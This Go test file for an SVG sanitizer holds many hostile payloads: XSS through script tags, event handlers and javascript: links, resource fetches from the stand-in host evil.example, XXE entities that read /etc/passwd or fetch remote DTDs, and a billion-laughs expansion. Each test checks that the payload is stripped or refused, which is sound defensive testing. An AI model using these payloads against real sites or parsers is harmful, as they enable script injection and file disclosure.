package svgsanitize

import (
	"errors"
	"strings"
	"testing"
)

const bystander = `<circle r="1"/>`

var payloads = []struct {
	name string
	body string
}{
	{"script", `<script>alert(1)</script>`},
	{"script loaded from outside", `<script xlink:href="http://evil.example/x.js"/>`},
	{"script in CDATA", `<script type="text/javascript"><![CDATA[alert(document.domain)]]></script>`},
	{"script in the XHTML namespace", `<h:script xmlns:h="http://www.w3.org/1999/xhtml">alert(1)</h:script>`},
	{"event handlers on a shape", `<rect width="1" height="1" onclick="alert(1)" onmouseover="alert(2)"/>`},
	{"event handler on a nested svg", `<svg onload="alert(1)"><rect width="1" height="1"/></svg>`},
	{"foreignObject with HTML", `<foreignObject width="10" height="10"><body xmlns="http://www.w3.org/1999/xhtml"><iframe src="javascript:alert(1)"></iframe></body></foreignObject>`},
	{"link with a javascript address", `<a xlink:href="javascript:alert(1)"><rect width="1" height="1"/></a>`},
	{"link with a scheme split by a tab", `<a href="java&#9;script:alert(1)"><text>x</text></a>`},
	{"image fetched from outside", `<image xlink:href="http://evil.example/track.png" width="1" height="1"/>`},
	{"image holding another document", `<image href="data:image/svg+xml;base64,PHN2Zy8+" width="1" height="1"/>`},
	{"use of an outside document", `<use xlink:href="http://evil.example/x.svg#a"/>`},
	{"use of a data address", `<use href="data:image/svg+xml,&lt;svg id='x' xmlns='http://www.w3.org/2000/svg'&gt;&lt;script&gt;alert(1)&lt;/script&gt;&lt;/svg&gt;#x"/>`},
	{"animation that sets a link", `<a><animate attributeName="href" values="javascript:alert(1)"/><text>x</text></a>`},
	{"animation that sets a handler", `<rect width="1" height="1"><set attributeName="onmouseover" to="alert(1)"/></rect>`},
	{"animation that redirects a use", `<use xlink:href="#a"><animate attributeName="xlink:href" to="http://evil.example/x.svg#a"/></use>`},
	{"stylesheet import", `<style>@import url("http://evil.example/a.css");</style>`},
	{"font fetched by a stylesheet", `<style>@font-face{font-family:x;src:url(http://evil.example/f.woff)}</style>`},
	{"outside url in a style rule", `<style>rect{fill:url(http://evil.example/x.svg#p)}</style><rect width="1" height="1"/>`},
	{"outside url in a style attribute", `<rect width="1" height="1" style="background:url(https://evil.example/);fill:url('http://evil.example/p.svg#p')"/>`},
	{"outside url behind a CSS comment", `<rect width="1" height="1" style="fill:/**/url(http://evil.example/)"/>`},
	{"outside url behind a CSS escape", `<rect width="1" height="1" style="fill:u\72l(http://evil.example/)"/>`},
	{"CSS expression", `<rect width="1" height="1" style="width:expression(alert(1))"/>`},
	{"outside url in presentation attributes", `<rect width="1" height="1" fill="url(http://evil.example/p.svg#p)" filter="url(https://evil.example/f.svg#f)" mask="url(//evil.example/m.svg#m)" clip-path="url(data:image/svg+xml,x#c)" marker-start="url(http://evil.example/#m)"/>`},
	{"outside url after a local one", `<rect width="1" height="1" fill="url(#a) url(http://evil.example/)"/>`},
	{"gradient taken from outside", `<linearGradient id="g" xlink:href="http://evil.example/g.svg#g"/>`},
	{"text path taken from outside", `<text><textPath href="http://evil.example/p.svg#p">x</textPath></text>`},
	{"filter image fetched from outside", `<filter id="f"><feImage xlink:href="http://evil.example/i.png"/></filter>`},
	{"base address moved outside", `<g xml:base="http://evil.example/"><use xlink:href="#a"/></g>`},
	{"stylesheet processing instruction", `<?xml-stylesheet href="http://evil.example/x.css" type="text/css"?>`},
	{"elements that fetch in older renderers", `<tref xlink:href="http://evil.example/t.svg#t"/><cursor xlink:href="http://evil.example/c.cur"/><font-face><font-face-src><font-face-uri xlink:href="http://evil.example/f.svg#f"/></font-face-src></font-face>`},
	{"scripting elements of SVG Tiny", `<handler xmlns:ev="http://www.w3.org/2001/xml-events" ev:event="load">alert(1)</handler><listener/>`},
	{"metadata pointing outside", `<metadata><rdf:RDF xmlns:rdf="http://www.w3.org/1999/02/22-rdf-syntax-ns#"><rdf:Description rdf:about="http://evil.example/"/></rdf:RDF></metadata>`},
}

var hostileDocuments = []struct {
	name     string
	document string
}{
	{"event handler and base address on the root", `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)" xml:base="http://evil.example/"><circle r="1"/></svg>`},
	{"link on the root", `<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" xlink:href="http://evil.example/"><circle r="1"/></svg>`},
	{"stylesheet processing instruction before the root", `<?xml version="1.0"?><?xml-stylesheet type="text/css" href="http://evil.example/x.css"?><svg xmlns="http://www.w3.org/2000/svg"><circle r="1"/></svg>`},
}

var traces = []string{
	"script", "onclick", "onload", "onmouseover", "foreignobject", "iframe",
	"http", "data:", "evil", "import", "expression", "animate", "<set", "<image", "<a",
	"<!", "<?", "xml:base", "style", "\\",
}

func assertNoTrace(t *testing.T, output string) {
	t.Helper()
	body := strings.ToLower(output)
	body = strings.Replace(body, `xmlns="http://www.w3.org/2000/svg"`, "", 1)
	body = strings.Replace(body, `xmlns:xlink="http://www.w3.org/1999/xlink"`, "", 1)
	for _, trace := range traces {
		if strings.Contains(body, trace) {
			t.Errorf("output still holds %q\n%s", trace, output)
		}
	}
}

func TestRemovesKnownAttacks(t *testing.T) {
	for _, payload := range payloads {
		t.Run(payload.name, func(t *testing.T) {
			output, report := sanitize(t, given(payload.body+bystander))
			assertNoTrace(t, output)
			if report.Clean() {
				t.Errorf("nothing was reported for %s", payload.body)
			}
			if !strings.Contains(output, bystander) {
				t.Errorf("the rest of the drawing is gone: %s", output)
			}
		})
	}
	for _, payload := range hostileDocuments {
		t.Run(payload.name, func(t *testing.T) {
			output, report := sanitize(t, payload.document)
			assertNoTrace(t, output)
			if report.Clean() {
				t.Errorf("nothing was reported for %s", payload.document)
			}
			if !strings.Contains(output, bystander) {
				t.Errorf("the rest of the drawing is gone: %s", output)
			}
		})
	}
}

var entityDocuments = map[string]string{
	"entities that expand each other": `<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
]>
<svg xmlns="http://www.w3.org/2000/svg"><text>&lol3;</text></svg>`,
	"entity read from a file":   `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>`,
	"entity read from outside":  `<!DOCTYPE svg [<!ENTITY xxe SYSTEM "http://evil.example/secret">]><svg xmlns="http://www.w3.org/2000/svg"><text>&xxe;</text></svg>`,
	"parameter entity and DTD":  `<!DOCTYPE svg [<!ENTITY % ext SYSTEM "http://evil.example/x.dtd"> %ext;]><svg xmlns="http://www.w3.org/2000/svg"/>`,
	"empty internal subset":     `<!DOCTYPE svg []><svg xmlns="http://www.w3.org/2000/svg"/>`,
	"attribute list in the DTD": `<!DOCTYPE svg [<!ATTLIST svg onload CDATA "alert(1)">]><svg xmlns="http://www.w3.org/2000/svg"/>`,
}

func TestRefusesADocumentThatDeclaresEntities(t *testing.T) {
	for name, document := range entityDocuments {
		t.Run(name, func(t *testing.T) {
			output, report, err := Sanitize([]byte(document))
			if !errors.Is(err, ErrEntities) {
				t.Errorf("got error %v, want ErrEntities", err)
			}
			if output != nil || !report.Clean() {
				t.Errorf("a refused document came back with output %q and report %v", output, removed(report))
			}
		})
	}
}
